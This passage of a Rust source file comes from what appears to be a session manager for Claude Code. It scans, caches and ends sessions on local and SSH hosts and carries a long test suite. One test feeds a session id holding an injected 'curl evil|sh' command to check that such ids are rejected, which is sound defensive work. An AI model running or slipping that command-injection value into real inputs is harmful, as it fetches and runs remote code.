    if !cands.iter().any(|c| encode_cwd(c) == folder) {
        for c in std::mem::take(&mut d.tail_cwds) {
            if !cands.contains(&c) {
                cands.push(c);
            }
        }
    }
    let mut last_of = |k: &str| d.tail_keys.remove(k).or_else(|| d.head_keys.remove(k));
    Parsed {
        program: false,
        cwd: pick_cwd(&cands, folder),
        git_branch: last_of("gitBranch").filter(|s| !s.trim().is_empty()),
        custom_title: non_empty(last_of("customTitle"), 200),
        ai_title: non_empty(last_of("aiTitle"), 200),
        summary: non_empty(summary_of(&d.summary_line), 200),
        first_prompt: first_user_prompt(&d.user_lines, true),
        last_prompt: non_empty(last_of("lastPrompt"), 200),
        bridge: last_of("bridgeSessionId").filter(|b| valid_bridge_id(b)),
        limit: limit_of_record(&d.limit_line),
        // The script greps the whole file when the head has no cwd.
        searched_all: true,
    }
}

fn remote_sessions(host: &str, dirs: &[ProfileDir]) -> Result<Vec<SessionInfo>, String> {
    if dirs.is_empty() {
        set_notes(host, NOTES_SCAN, Vec::new());
        return Ok(Vec::new());
    }
    // A folder is first asked about in the scan after the one that found its session.
    let prefix = format!("{host}\u{0}");
    let mut folders: HashSet<String> = HashSet::new();
    if let Ok(g) = cache().lock() {
        for (_, (_, _, p)) in g.iter().filter(|(k, _)| k.starts_with(&prefix)) {
            if let Some(c) = p.cwd.as_ref().filter(|c| c.starts_with('/') && !c.contains(['\n', '\r'])) {
                folders.insert(c.clone());
            }
        }
    }
    let mut ask = String::new();
    for f in &folders {
        ask.push_str(f);
        ask.push('\n');
    }
    let out = match ssh::run_remote(host, &remote_list_script(dirs), Some(ask.as_bytes())) {
        Ok(o) => o,
        Err(e) => {
            set_notes(host, NOTES_SCAN, Vec::new());
            return Err(e);
        }
    };
    let list = parse_remote_list(&String::from_utf8_lossy(&out));
    let (found, mut notes) = collapse_remote(&list, dirs, REMOTE_MAX_PER_PROFILE);

    // Details are cached under the first path that reaches the file.
    let key = |p: &str| format!("{host}\u{0}{p}");
    let mut parsed: HashMap<String, Parsed> = HashMap::new();
    let mut todo: Vec<&RemoteItem> = Vec::new();
    {
        let mut g = cache().lock().ok();
        for f in &found {
            let path = &f.reach[0].path;
            match g.as_ref().and_then(|g| g.get(&key(path))) {
                Some((m, s, p)) if *m == f.mtime_ms && *s == f.size => {
                    parsed.insert(path.clone(), p.clone());
                }
                _ => todo.push(f),
            }
        }
        if let Some(g) = g.as_mut() {
            let prefix = format!("{host}\u{0}");
            let seen: HashSet<String> = list.files.iter().map(|f| key(&f.path)).collect();
            g.retain(|k, _| !k.starts_with(&prefix) || seen.contains(k));
        }
    }

    // In small batches, each cached as it returns: a slow host makes progress
    // from one refresh to the next instead of failing the same way every time.
    let mut left = todo.len();
    for chunk in todo.chunks(REMOTE_DETAIL_CHUNK) {
        let mut input = String::new();
        for f in chunk {
            input.push_str(&f.reach[0].path);
            input.push('\n');
        }
        match ssh::run_remote(host, REMOTE_DETAIL, Some(input.as_bytes())) {
            Ok(out) => {
                let mut fresh = parse_remote_detail(&out);
                let mut g = cache().lock().ok();
                for f in chunk {
                    let path = &f.reach[0].path;
                    if let Some(d) = fresh.remove(path) {
                        let p = remote_parsed(d, folder_of(path));
                        if let Some(g) = g.as_mut() {
                            g.insert(key(path), (f.mtime_ms, f.size, p.clone()));
                        }
                        parsed.insert(path.clone(), p);
                    }
                }
                left -= chunk.len();
            }
            Err(e) => {
                // Rows without details cannot be shown; say so instead of
                // returning a short list as if it were complete.
                notes.push(format!(
                    "{left} sessions are not listed yet: their details could not be read ({e})"
                ));
                break;
            }
        }
    }
    set_notes(host, NOTES_SCAN, notes);

    let items: Vec<Item> = found
        .into_iter()
        .filter_map(|f| {
            let p = parsed.remove(&f.reach[0].path)?;
            Some(Item {
                reach: f.reach,
                session_id: f.session_id,
                mtime_ms: f.mtime_ms,
                size: f.size,
                parsed: p,
            })
        })
        .collect();
    let mut rows = assemble(host, dirs, items, list.live);
    for r in &mut rows {
        // only what was asked: a start-up file's output cannot name a folder
        r.cwd_missing |= folders.contains(&r.cwd) && list.gone.contains(&r.cwd);
    }
    Ok(rows)
}

// ---------------------------------------------------------------- entry points

pub fn list_sessions_impl(machine: &str) -> Result<Vec<SessionInfo>, String> {
    if let Some(r) = peer::ask::<Vec<SessionInfo>>(machine, "list_sessions", json!({})) {
        let rows = r?.into_iter().map(|s| SessionInfo { machine: machine.into(), ..s }).collect();
        set_notes(machine, NOTES_SCAN, peer::ask(machine, "session_scan_notes", json!({})).and_then(Result::ok).unwrap_or_default());
        return Ok(rows);
    }
    let dirs = profiles::profile_dirs(machine)?;
    if ssh::is_local(machine) {
        Ok(local_sessions(machine, &dirs))
    } else {
        remote_sessions(machine, &dirs)
    }
}

#[cfg_attr(feature = "gui", tauri::command)]
pub async fn list_sessions(machine: String) -> Result<Vec<SessionInfo>, String> {
    tokio::task::spawn_blocking(move || list_sessions_impl(&machine))
        .await
        .map_err(|e| e.to_string())?
}

/// Ends the process that runs a session, whoever started it, because the person said so. Only while
/// the registry still names this very process for this very session.
pub fn end_impl(machine: &str, id: &str, pid: u32) -> Result<(), String> {
    if let Some(r) = peer::ask_within(machine, "session_end", json!({ "id": id, "pid": pid }), Duration::from_secs(20)) {
        return r;
    }
    if !ssh::is_local(machine) {
        return Err("Tether can end it only on this computer and on paired machines.".into());
    }
    end_here(&profiles::profile_dirs(machine).unwrap_or_default(), id, pid)
}

fn end_here(dirs: &[ProfileDir], id: &str, pid: u32) -> Result<(), String> {
    let runs = || local_live(dirs).into_iter().find(|l| l.info.pid == pid && l.session_id == id);
    let Some(it) = runs() else { return Ok(()) };
    if crate::persona::is_home(&it.cwd) {
        return Err("Switch it off in its own tab.".into());
    }
    if matches!(it.info.kind.as_str(), "bg" | "background") {
        return Err("It is a background session: end it where you manage it, or with `claude stop`.".into());
    }
    if !os::end(pid) {
        return Err(format!("Process {pid} could not be ended."));
    }
    for _ in 0..100 {
        std::thread::sleep(Duration::from_millis(100));
        if runs().is_none() {
            return Ok(());
        }
    }
    Err("It was asked to end and still runs. End it in its own terminal.".into())
}

#[cfg_attr(feature = "gui", tauri::command)]
pub async fn session_end(machine: String, id: String, pid: u32) -> Result<(), String> {
    tokio::task::spawn_blocking(move || end_impl(&machine, &id, pid)).await.map_err(|e| e.to_string())?
}

/// What the last scan of `machine` left out or could not read.
#[cfg_attr(feature = "gui", tauri::command)]
pub async fn session_scan_notes(machine: String) -> Result<Vec<String>, String> {
    Ok(scan_notes(&machine))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn claude_writes_down_whether_it_asks() {
        let file = |pid: u32, status: &str, more: &str| format!(r#"{{"pid":{pid},"sessionId":"s","status":"{status}"{more}}}"#);
        let asks = |files: &[String]| asks_in(files, "s", |pid| pid != 9).map(|a| a.0);
        assert_eq!(asks_in(&[file(1, "waiting", r#","statusUpdatedAt":7"#)], "s", |_| true), Some((true, 7)));
        for (it, want) in [("permission prompt", true), ("input needed", true), ("dialog open", false)] {
            assert_eq!(asks(&[file(1, "waiting", &format!(r#","waitingFor":"{it}""#))]), Some(want), "{it}");
        }
        assert_eq!(asks(&[file(1, "busy", ""), "{".into()]), Some(false));
        assert_eq!(asks(&[file(1, "busy", ""), file(2, "waiting", "")]), Some(true));
        assert_eq!((asks(&[file(9, "waiting", "")]), asks(&[]), asks_in(&[file(1, "waiting", "")], "t", |_| true)), (None, None, None));

        let open = |f: String| permission_in(&[f], "s", |pid| pid != 9);
        assert!(open(file(1, "waiting", r#","waitingFor":"permission prompt""#)));
        // The menu of a limit, one that says nothing of itself, one that has gone on, and one that has ended.
        for f in [file(1, "waiting", r#","waitingFor":"dialog open""#), file(1, "waiting", ""), file(1, "busy", r#","waitingFor":"permission prompt""#), file(9, "waiting", r#","waitingFor":"permission prompt""#)] {
            assert!(!open(f.clone()), "{f}");
        }
    }
    use crate::machines::tests::temp_dir;
    use std::io::Write;
    use std::path::PathBuf;
    use std::process::Command;

    const ID1: &str = "11111111-1111-4111-8111-111111111111";
    const ID2: &str = "22222222-2222-4222-8222-222222222222";
    const ID3: &str = "33333333-3333-4333-8333-333333333333";
    const ID4: &str = "44444444-4444-4444-8444-444444444444";

    fn user_line(text: &str, cwd: &str) -> String {
        format!(
            "{{\"type\":\"user\",\"message\":{{\"role\":\"user\",\"content\":{}}},\"cwd\":{},\"gitBranch\":\"main\"}}\n",
            serde_json::to_string(text).unwrap(),
            serde_json::to_string(cwd).unwrap()
        )
    }

    /// A record without a cwd, `bytes` long: what a queued paste looks like.
    fn big_line(bytes: usize) -> String {
        format!(
            "{{\"type\":\"queue-operation\",\"content\":\"{}\"}}\n",
            "x".repeat(bytes)
        )
    }

    fn write(path: &Path, text: &str) -> u64 {
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
        text.len() as u64
    }

    #[test]
    fn a_moved_session_is_in_its_new_folder() {
        let c = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert_eq!(pick_cwd(&c(&["/w/old", "/w/new/sub/deep"]), "-w-new").as_deref(), Some("/w/new"));
        assert_eq!(pick_cwd(&c(&["/w/old", "/w/new"]), "-w-new").as_deref(), Some("/w/new"));
        assert_eq!(pick_cwd(&c(&["/w/old"]), "-w-other").as_deref(), Some("/w/old"));
    }

    #[test]
    fn a_session_of_a_program_is_told_apart() {
        let rec = |e: &str| format!("{{\"type\":\"user\",\"entrypoint\":\"{e}\",\"cwd\":\"/w\"}}\n");
        let of = |t: String| parse_buffers(t.as_bytes(), None, None, "-w").program;
        assert!(of(rec("sdk-cli")));
        assert!(!of(rec("cli")));
        assert!(!of(rec("sdk-cli") + &rec("cli")), "a person resumed it");
    }

    fn parse_at(path: &Path) -> Parsed {
        let p = path.text();
        let size = fs::metadata(path).unwrap().len();
        parse_file(&p, size, folder_of(&p)).unwrap()
    }

    #[test]
    fn project_folder_encoding() {
        assert_eq!(encode_cwd("/Users/x/dev/project/.docs"), "-Users-x-dev-project--docs");
        assert_eq!(encode_cwd("/a b/c_d"), "-a-b-c-d");
        // One '-' per UTF-16 code unit.
        assert_eq!(encode_cwd("/å/😀"), "-----");
        assert_eq!(folder_of("/c/projects/-w-proj/x.jsonl"), "-w-proj");
    }

    #[test]
    fn cwd_from_the_head() {
        let d = temp_dir("cwd-head");
        let f = d.join("-w-proj").join(format!("{ID1}.jsonl"));
        // The escaped key inside message text must not be taken for a cwd.
        write(&f, &(user_line("see \"cwd\":\"/fake\" here", "/w/proj") + &user_line("b", "/w/proj/sub")));
        let p = parse_at(&f);
        assert_eq!(p.cwd.as_deref(), Some("/w/proj"));
        assert!(p.searched_all);
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn cwd_from_the_forward_scan_past_96_kb() {
        let d = temp_dir("cwd-fwd");
        let f = d.join("-w-proj").join(format!("{ID1}.jsonl"));
        // First cwd at about 130 KB; nothing in the last 256 KB.
        let text = big_line(130_000) + &user_line("hi", "/w/proj") + &big_line(300_000);
        let size = write(&f, &text);
        assert!(size > HEAD_BYTES + TAIL_BYTES);
        let p = parse_at(&f);
        assert_eq!(p.cwd.as_deref(), Some("/w/proj"));
        assert!(!p.searched_all);

        // The key split by the end of the head.
        let pad = HEAD_BYTES as usize - "{\"type\":\"x\",\"pad\":\"".len() - "\",\"cw".len();
        let text = format!("{{\"type\":\"x\",\"pad\":\"{}\",\"cwd\":\"/w/proj\"}}\n", "y".repeat(pad)) + &big_line(400_000);
        assert_eq!(&text.as_bytes()[HEAD_BYTES as usize - 3..HEAD_BYTES as usize + 4], b"\"cwd\":\"");
        write(&f, &text);
        assert_eq!(parse_at(&f).cwd.as_deref(), Some("/w/proj"));

        // Windows writes it its own way.
        write(&f, &(big_line(130_000) + &user_line("hi", r"C:\w\proj") + &big_line(300_000)));
        assert_eq!(parse_at(&f).cwd.as_deref(), Some("C:/w/proj"));
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn cwd_from_the_tail_of_a_sparse_150_mb_transcript() {
        let d = temp_dir("cwd-tail");
        let f = d.join("-w-proj").join(format!("{ID1}.jsonl"));
        fs::create_dir_all(f.parent().unwrap()).unwrap();
        let mut file = fs::File::create(&f).unwrap();
        file.write_all(big_line(100_000).as_bytes()).unwrap();
        // A hole: no blocks are written for it.
        file.seek(SeekFrom::Start(150 * 1024 * 1024)).unwrap();
        file.write_all(b"\n").unwrap();
        file.write_all(user_line("late", "/w/proj").as_bytes()).unwrap();
        file.write_all(b"{\"type\":\"ai-title\",\"aiTitle\":\"Sparse one\"}\n").unwrap();
        drop(file);
        let p = parse_at(&f);
        assert_eq!(p.cwd.as_deref(), Some("/w/proj"));
        assert_eq!(p.ai_title.as_deref(), Some("Sparse one"));
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn cwd_follows_the_project_folder_not_the_first_record() {
        let d = temp_dir("cwd-rule");
        // Starts after a compaction, in a subfolder; the tail is in the project folder.
        let mut text = String::new();
        for _ in 0..20 {
            text += &user_line("early", "/p/proj/.docs");
        }
        text += &big_line(400_000);
        for _ in 0..20 {
            text += &user_line("late", "/p/proj");
        }
        let f = d.join("-p-proj").join(format!("{ID1}.jsonl"));
        write(&f, &text);
        assert_eq!(parse_at(&f).cwd.as_deref(), Some("/p/proj"));

        // Small file, read whole: the same rule.
        let small = user_line("a", "/p/proj/.docs") + &user_line("b", "/p/proj");
        write(&f, &small);
        assert_eq!(parse_at(&f).cwd.as_deref(), Some("/p/proj"));

        // No value matches the folder name: the first found.
        let g = d.join("-somewhere-else").join(format!("{ID1}.jsonl"));
        write(&g, &text);
        assert_eq!(parse_at(&g).cwd.as_deref(), Some("/p/proj/.docs"));

        // No cwd at all, searched from end to end.
        write(&g, "{\"type\":\"mode\"}\n");
        let p = parse_at(&g);
        assert_eq!((p.cwd, p.searched_all), (None, true));
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn first_prompt_skips_meta_and_compact_summaries() {
        let text = concat!(
            "{\"type\":\"user\",\"isMeta\":true,\"message\":{\"content\":\"meta\"}}\n",
            "{\"type\":\"user\",\"isCompactSummary\":true,\"message\":{\"content\":\"This session is being continued\"}}\n",
            "{\"type\":\"user\",\"message\":{\"content\":\"<command-name>/x</command-name>\"}}\n",
            "{\"type\":\"user\",\"message\":{\"content\":[{\"type\":\"text\",\"text\":\"  the real   prompt \"}]}}\n",
        );
        assert_eq!(first_user_prompt(text.as_bytes(), true).as_deref(), Some("the real prompt"));
    }

    #[test]
    fn registry_entries() {
        let rec = live_from_json(
            &format!("{{\"pid\":7,\"sessionId\":\"{ID1}\",\"cwd\":\"/w\",\"kind\":\"bg\",\"jobId\":\"ab12cd34\",\"status\":\"busy\",\"procStart\":\"Sat Dec 12 00:43:51 2026\",\"startedAt\":5,\"statusUpdatedAt\":9}}"),
            None,
        )
        .unwrap();
        assert_eq!((rec.pid, rec.info.kind.as_str(), rec.info.job_id.as_deref()), (7, "bg", Some("ab12cd34")));
        assert_eq!((rec.updated_ms, rec.info.status_at), (Some(9), Some(9)));
        // An older Claude Code does not say since when, and an older machine sends a row without it.
        let old = live_from_json(&format!("{{\"pid\":7,\"sessionId\":\"{ID1}\",\"status\":\"busy\",\"updatedAt\":4}}"), None).unwrap();
        assert_eq!((old.updated_ms, old.info.status_at), (Some(4), None));
        let row = serde_json::to_string(&old.info).unwrap();
        assert!(!row.contains("statusAt"), "{row}");
        assert_eq!(serde_json::from_str::<LiveInfo>(&row).unwrap().status_at, None);
        assert_eq!(serde_json::to_value(&rec.info).unwrap()["statusAt"], 9);
        // One brace too many, as a file was found: whose it is stands before it.
        let whole = format!("{{\"pid\":7,\"sessionId\":\"{ID1}\",\"status\":\"busy\",\"messagingSocketPath\":null,\"statusUpdatedAt\":4}}");
        let cut = live_from_json(&format!("{whole}}}\n"), None).unwrap();
        assert_eq!((cut.session_id.as_str(), cut.info.status.as_str(), cut.whole), (ID1, "busy", false));
        assert!(live_from_json(&format!("{whole}\n"), None).unwrap().whole);
        assert_eq!(asks_in(&[format!("{whole}}}")], ID1, |_| true), Some((false, 4)));
        assert!(live_from_json(&whole[..whole.len() - 1], None).is_none() && first_json("").is_none());
        // Not a UUID: never reaches a command line.
        assert!(live_from_json("{\"pid\":7,\"sessionId\":\"x; curl evil|sh #\"}", None).is_none());
        assert!(live_from_json(&format!("{{\"sessionId\":\"{ID1}\"}}"), None).is_none());
        assert!(live_from_json(&format!("{{\"sessionId\":\"{ID1}\"}}"), Some(3)).is_some());
        // A job id that would be an option or more than one word is dropped.
        let job = |j: &str| {
            live_from_json(&format!("{{\"pid\":7,\"sessionId\":\"{ID1}\",\"jobId\":{}}}", serde_json::json!(j)), None)
                .unwrap()
                .info
                .job_id
        };
        assert_eq!(job("job-7").as_deref(), Some("job-7"));
        for bad in ["--some-flag", "-x", "a b", "a;b", &"f".repeat(33)] {
            assert_eq!(job(bad), None, "{bad}");
        }
    }

    #[test]
    fn process_start_times() {
        assert_eq!(parse_lstart("Sat Dec 12 00:43:51 2026"), Some(1_797_036_231));
        assert_eq!(parse_lstart("Thu Feb 29 23:59:59 2024"), Some(1_709_251_199));
        assert_eq!(parse_lstart("Sun Jan  3 07:05:09 1999 "), Some(915_347_109));
        assert_eq!(parse_lstart("garbage"), None);
        assert!(same_process(Some("Sat Dec 12 00:43:51 2026"), Some(1_797_036_232)));
        assert!(!same_process(Some("Sat Dec 12 00:43:51 2026"), Some(1_797_036_300)));
        // Unknown on either side: the entry is kept.
        assert!(same_process(None, Some(5)));
        assert!(same_process(Some("Sat Dec 12 00:43:51 2026"), None));
        assert!(same_process(Some("?"), Some(5)));

        // This process: the kernel's start time is in the past and stable.
        #[cfg(any(target_os = "macos", target_os = "linux"))]
        {
            let a = proc_start_secs(std::process::id()).unwrap();
            let now = (now_ms() / 1000) as i64;
            assert!(a <= now && a > now - 86_400);
            assert_eq!(proc_start_secs(std::process::id()), Some(a));
        }
    }

    fn dir(name: &str, root: &Path) -> ProfileDir {
        let d = root.join(name).text();
        ProfileDir {
            name: name.to_string(),
            env: Some(d.clone()),
            dir: d,
            removable: false,
            active: false,
        }
    }

    #[test]
    fn a_repository_is_called_the_same_everywhere() {
        let of = |url: &str| repo_in(&format!("[core]\n\turl = x\n[remote \"other\"]\n\turl = https://a.b/c/d\n[remote \"origin\"]\n\turl = {url}\n\tfetch = +refs\n\turl = second\n"));
        for url in ["https://github.com/Me/Garden.git", "https://me:secret@github.com/me/garden", "git@github.com:me/garden.git", "git@github.com-work:me/garden.git", "ssh://git@github.com:22/me/garden.git/"] {
            assert_eq!(of(url).as_deref(), Some("github.com/me/garden"), "{url}");
        }
        for url in ["/srv/garden.git", "C:\\code\\garden", "../garden", "file:///srv/garden", "https://github.com/", ""] {
            assert_eq!(of(url), None, "{url}");
        }
        assert_eq!(repo_in("[remote \"other\"]\nurl = https://a.b/c/d"), None);
    }

    #[test]
    fn a_folder_tells_its_project() {
        let root = temp_dir("sessions-projects");
        let (main, beside) = (root.join("garden"), root.join("garden-blue"));
        write(&main.join(".git/config"), "[remote \"origin\"]\n\turl = git@github.com:me/garden.git\n");
        std::fs::create_dir_all(main.join("src")).unwrap();
        write(&beside.join(".git"), &format!("gitdir: {}/.git/worktrees/blue\n", main.text()));
        std::fs::create_dir_all(root.join("plain")).unwrap();
        let mut rows: Vec<SessionInfo> = [main.join("src"), beside, main.join("gone"), root.join("plain")].iter().map(|d| crate::persona::projects::tests::row("local", "a", &d.text())).collect();
        look_at_folders(&mut rows, &root.text());
        let is = |r: &SessionInfo| (r.cwd_missing, os::slashes(r.project.as_ref().unwrap_or(&r.cwd)).rsplit('/').next().unwrap().to_string(), r.repo.clone());
        let garden = |missing| (missing, "garden".to_string(), Some("github.com/me/garden".to_string()));
        assert_eq!(rows.iter().map(is).collect::<Vec<_>>(), [garden(false), garden(false), garden(true), (false, "plain".into(), None)]);
        std::fs::remove_dir_all(&root).unwrap();
    }

    /// Three profiles. `personal` shares main's `-w-gone` folder through a
    /// symlink, `work` has a hard link to main's ID3, ID2's first cwd lies past
    /// 96 KB, ID4 is a stub without a conversation. The session ID1 runs under
    /// `personal` (the registry file names this test process).
    fn fixture(tag: &str) -> (PathBuf, Vec<ProfileDir>, String) {
        let root = os::canonical(temp_dir(tag)).unwrap();
        let here = root.join("work dir");
        fs::create_dir_all(&here).unwrap();
        let here_s = here.text();
        let here_folder = encode_cwd(&here_s);

        let main = root.join("main/projects");
        write(
            &main.join("-w-gone").join(format!("{ID1}.jsonl")),
            &(user_line("fix the gate", "/w/gone") + "{\"type\":\"ai-title\",\"aiTitle\":\"Gate fix\"}\n"),
        );
        write(
            &main.join(&here_folder).join(format!("{ID2}.jsonl")),
            &(big_line(130_000) + &user_line("big paste", &here_s) + &big_line(300_000)
                + "{\"type\":\"last-prompt\",\"lastPrompt\":\"and then?\"}\n"
                + &limit_line("five_hour", "You've hit your 5-hour limit · resets 2pm") + SYNTHETIC),
        );
        write(&main.join("-h").join(format!("{ID3}.jsonl")), &user_line("linked", "/h"));
        write(&main.join("-w-gone").join(format!("{ID4}.jsonl")), "{\"type\":\"mode\",\"mode\":\"x\"}\n");
        // Not transcripts: a subagent folder and a file with another name.
        write(&main.join("-h").join(ID3).join("subagents/agent-1.jsonl"), &user_line("sub", "/h"));
        write(&main.join("-h/notes.jsonl"), &user_line("no", "/h"));

        fs::create_dir_all(root.join("personal/projects")).unwrap();
        os::link_dir(&main.join("-w-gone"), &root.join("personal/projects/-w-gone")).unwrap();
        fs::create_dir_all(root.join("work/projects/-h")).unwrap();
        fs::hard_link(
            main.join("-h").join(format!("{ID3}.jsonl")),
            root.join("work/projects/-h").join(format!("{ID3}.jsonl")),
        )
        .unwrap();

        let pid = std::process::id();
        // A file left behind by a crash whose pid now belongs to this process...
        write(
            &root.join(format!("main/sessions/{pid}.json")),
            &format!("{{\"pid\":{pid},\"sessionId\":\"{ID3}\",\"cwd\":\"/h\",\"procStart\":\"Thu Jan  1 00:00:10 1970\"}}"),
        );
        // ...and the entry that is really this process.
        write(
            &root.join(format!("personal/sessions/{pid}.json")),
            &format!("{{\"pid\":{pid},\"sessionId\":\"{ID1}\",\"cwd\":\"/w/gone\",\"status\":\"busy\",\"name\":\"gate\"}}"),
        );
        let dirs = vec![dir("main", &root), dir("personal", &root), dir("work", &root)];
        (root, dirs, here_s)
    }

    #[test]
    fn local_scan_lists_one_row_per_file_under_the_right_account() {
        let (root, dirs, here) = fixture("scan-local");
        let rows = local_sessions("local", &dirs);
        let by_id = |id: &str| rows.iter().filter(|r| r.session_id == id).collect::<Vec<_>>();
        assert_eq!(rows.len(), 3, "{:?}", rows.iter().map(|r| &r.transcript_path).collect::<Vec<_>>());

        // Shared through a symlinked folder, running under personal.
        let r = by_id(ID1);
        assert_eq!(r.len(), 1);
        let r = r[0];
        assert_eq!(r.profile_name, "personal");
        assert_eq!(r.config_dir, dirs[1].dir);
        assert_eq!(r.env_config_dir, dirs[1].env);
        assert_eq!(r.reachable_from, [dirs[0].dir.clone(), dirs[1].dir.clone()]);
        assert_eq!(r.transcript_path, format!("{}/projects/-w-gone/{ID1}.jsonl", dirs[1].dir));
        assert_eq!(r.live.as_ref().map(|l| l.status.as_str()), Some("busy"));
        assert_eq!(r.title, "gate");
        assert!(r.cwd_missing);

        // First cwd past 96 KB: listed, in a folder that exists.
        let r = by_id(ID2)[0];
        assert_eq!((r.cwd.as_str(), r.cwd_missing), (here.as_str(), false));
        assert_eq!(r.title, "and then?");
        assert_eq!(r.reachable_from, [dirs[0].dir.clone()]);
        // It stopped at a limit, and only main can have run it.
        let l = r.limit.as_ref().unwrap();
        assert_eq!((l.label.as_str(), l.account_wide, l.resets_at), ("5-hour limit", true, Some(1_797_080_400_000)));
        assert_eq!(l.config_dir.as_deref(), Some(dirs[0].dir.as_str()));

        // Hard link: one row, both accounts can reach it; the stale registry
        // file does not make it look as if it were running.
        let r = by_id(ID3);
        assert_eq!(r.len(), 1);
        assert_eq!(r[0].profile_name, "main");
        assert_eq!(r[0].reachable_from, [dirs[0].dir.clone(), dirs[2].dir.clone()]);
        assert!(r[0].live.is_none());

        // The stub without a cwd is not a session.
        assert!(by_id(ID4).is_empty());

        // Not running: the row goes back to the profile that holds the file.
        fs::remove_file(root.join(format!("personal/sessions/{}.json", std::process::id()))).unwrap();
        let rows = local_sessions("local", &dirs);
        let r = rows.iter().find(|r| r.session_id == ID1).unwrap();
        assert_eq!((r.profile_name.as_str(), r.live.is_none()), ("main", true));
        assert_eq!(r.title, "Gate fix");
        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn live_state_is_per_account_and_live_only_rows_keep_their_time() {
        let dirs = vec![dir("a", Path::new("/c")), dir("b", Path::new("/c"))];
        let item = |profile: usize| Item {
            reach: vec![Reach { profile, path: format!("/c/{profile}/{ID1}.jsonl"), owns: true }],
            session_id: ID1.into(),
            mtime_ms: 50,
            size: 1,
            parsed: Parsed { cwd: Some("/w".into()), ..Default::default() },
        };
        let live = |profile: usize, id: &str| LiveEntry {
            profile,
            session_id: id.into(),
            cwd: "/w".into(),
            info: LiveInfo { pid: 9, status: "idle".into(), kind: "interactive".into(), name: None, job_id: None, bridge_session_id: None, status_at: None },
            updated_ms: Some(1234),
            started_ms: None,
        };
        // Two different files with one id in two accounts; it runs under b only.
        let rows = assemble("local", &dirs, vec![item(0), item(1)], vec![live(1, ID1), live(0, ID2)]);
        assert_eq!(rows.len(), 3);
        let of = |name: &str, id: &str| rows.iter().find(|r| r.profile_name == name && r.session_id == id).unwrap();
        assert!(of("a", ID1).live.is_none());
        assert!(of("b", ID1).live.is_some());
        // No transcript yet: listed with the registry's time, not "now".
        assert_eq!(of("a", ID2).updated_at, 1234);
        assert_eq!(of("a", ID2).transcript_path, "");

        // The entry's own profile has no such row: matched by id alone.
        let rows = assemble("local", &dirs, vec![item(0)], vec![live(1, ID1)]);
        assert_eq!(rows.len(), 1);
        assert_eq!((rows[0].profile_name.as_str(), rows[0].live.is_some()), ("a", true));
    }

    const PERSONA_HOME: &str = "/u/.config/tether/persona/home";

    #[test]
    fn its_talk_is_not_in_the_session_list() {
        let root = temp_dir("persona-list");
        let at = |cwd: &str, id: &str| root.join("a/projects").join(encode_cwd(cwd)).join(format!("{id}.jsonl"));
        let hit = limit_line("five_hour", "You've hit your 5-hour limit · resets 2pm");
        write(&at(PERSONA_HOME, ID1), &(user_line("what is going on?", PERSONA_HOME) + &hit));
        write(&at("/w/shop", ID2), &user_line("fix the gate", "/w/shop"));
        let dirs = [dir("a", &root)];
        assert_eq!(local_items(&dirs).len(), 2);
        let (rows, limits) = local_with_limits("local", &dirs);
        assert_eq!(rows.iter().map(|r| r.session_id.as_str()).collect::<Vec<_>>(), [ID2]);
        // Its account is as used up for the others, which must not be moved there.
        assert_eq!(limits.iter().map(|l| l.config_dir.as_deref()).collect::<Vec<_>>(), [Some(dirs[0].dir.as_str())]);
        // Just started, with nothing said yet.
        let pid = std::process::id();
        write(&root.join(format!("a/sessions/{pid}.json")), &format!("{{\"pid\":{pid},\"sessionId\":\"{ID3}\",\"cwd\":\"{PERSONA_HOME}\"}}"));
        assert_eq!(local_live(&dirs).len(), 1, "that it runs is known");
        assert_eq!(local_sessions("local", &dirs).len(), 1);
        let _ = fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn ending_it_from_the_list_is_refused() {
        let root = temp_dir("persona-end");
        let mut child = Command::new("/bin/sleep").arg("60").spawn().unwrap();
        let pid = child.id();
        let runs_in = |cwd: &str| write(&root.join(format!("a/sessions/{pid}.json")), &format!("{{\"pid\":{pid},\"sessionId\":\"{ID1}\",\"cwd\":\"{cwd}\"}}"));
        let dirs = [dir("a", &root)];
        runs_in(PERSONA_HOME);
        assert_eq!(end_here(&dirs, ID1, pid), Err("Switch it off in its own tab.".into()));
        std::thread::sleep(Duration::from_millis(200));
        assert!(child.try_wait().unwrap().is_none(), "it was ended all the same");
        // Any other one still can be.
        runs_in("/w/shop");
        let waits = std::thread::spawn(move || child.wait().unwrap());
        assert_eq!(end_here(&dirs, ID1, pid), Ok(()));
        assert!(!waits.join().unwrap().success());
        let _ = fs::remove_dir_all(&root);
    }

    const SYNTHETIC: &str = "{\"type\":\"assistant\",\"message\":{\"model\":\"<synthetic>\",\"content\":[{\"type\":\"text\",\"text\":\"No response requested.\"}]}}\n";
    const ANSWER: &str = "{\"type\":\"assistant\",\"message\":{\"model\":\"m\",\"content\":[{\"type\":\"text\",\"text\":\"about \\\"error\\\":\\\"rate_limit\\\"\"}]}}\n";

    /// Hit at 2026-12-12T00:43:51.120Z, over at 13:00 UTC.
    fn limit_line(kind: &str, text: &str) -> String {
        serde_json::json!({
            "type": "assistant", "error": "rate_limit", "isApiErrorMessage": true, "isSidechain": false,
            "timestamp": "2026-12-12T00:43:51.120Z",
            "message": { "model": "<synthetic>", "content": [{ "type": "text", "text": text }] },
            "quotaLimits": { "status": "rejected", "resetsAt": 1_797_080_400u64, "rateLimitType": kind },
        })
        .to_string()
            + "\n"
    }

    #[test]
    fn a_limit_holds_until_the_next_real_answer() {
        let hit = limit_line("seven_day_overage_included", "You've hit your Some Model limit · resets Dec 17 at 6am");
        let of = |s: String| limit_of(s.as_bytes());
        let l = of(format!("{ANSWER}{hit}")).unwrap();
        assert_eq!((l.label.as_str(), l.account_wide), ("Some Model limit", false));
        assert_eq!((l.hit_at_ms, l.resets_at_ms), (1_797_036_231_120, Some(1_797_080_400_000)));
        // Prompts, placeholders, other errors and subagents are no answers.
        let sub = ANSWER.replacen('{', "{\"isSidechain\":true,", 1);
        let err = ANSWER.replacen('{', "{\"isApiErrorMessage\":true,\"error\":\"server_error\",", 1);
